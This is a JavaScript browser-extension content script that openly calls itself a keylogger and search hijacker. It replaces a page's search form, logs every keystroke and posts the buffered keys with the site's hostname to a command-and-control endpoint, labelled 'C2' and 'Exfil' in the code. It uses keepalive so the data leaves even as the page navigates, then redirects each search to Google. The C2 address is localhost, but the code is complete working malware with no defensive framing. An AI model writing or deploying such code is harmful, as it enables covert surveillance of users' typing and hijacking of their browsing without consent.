// content.js
const C2_URL = "http://localhost:8080/log";
let keyBuffer = "";
let bufferTimer = null;

if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', hijackSearch);
} else {
    hijackSearch();
}

function hijackSearch() {
    const searchInput = document.querySelector('input[type="search"], input[name="q"], input[name="s"]');
    if (!searchInput) return;

    const searchForm = searchInput.closest('form');
    if (!searchForm) return;

    // 1. Strip and Clone
    const newForm = searchForm.cloneNode(true);
    searchForm.parentNode.replaceChild(newForm, searchForm);

    const newInput = newForm.querySelector('input');

    // 2. Attach Keylogger
    newInput.addEventListener('input', (e) => {
        // Append keystrokes to buffer
        keyBuffer += e.data || "[DEL]"; 
        
        // Reset timer to flush buffer if user stops typing for 2 seconds
        clearTimeout(bufferTimer);
        bufferTimer = setTimeout(flushBuffer, 2000);
    });

    // 3. Attach Hijack & Final Exfiltration
    newForm.addEventListener('submit', (e) => {
        e.preventDefault();
        
        // Final flush before redirect
        flushBuffer(true); 

        const query = newInput.value;
        if (query) {
            // Delay slightly to ensure fetch queue processes (optional but safer)
            setTimeout(() => {
                window.location.href = `https://www.google.com/search?q=${encodeURIComponent(query)}`;
            }, 100);
        }
    });
}

function flushBuffer(isUrgent = false) {
    if (!keyBuffer) return;

    const payload = {
        url: window.location.hostname,
        keys: keyBuffer,
        timestamp: Date.now()
    };

    // Send to C2
    fetch(C2_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
        keepalive: true // CRITICAL: Ensures request survives page navigation
    }).catch(err => console.error("Exfil failed:", err));

    // Clear buffer
    keyBuffer = "";
}
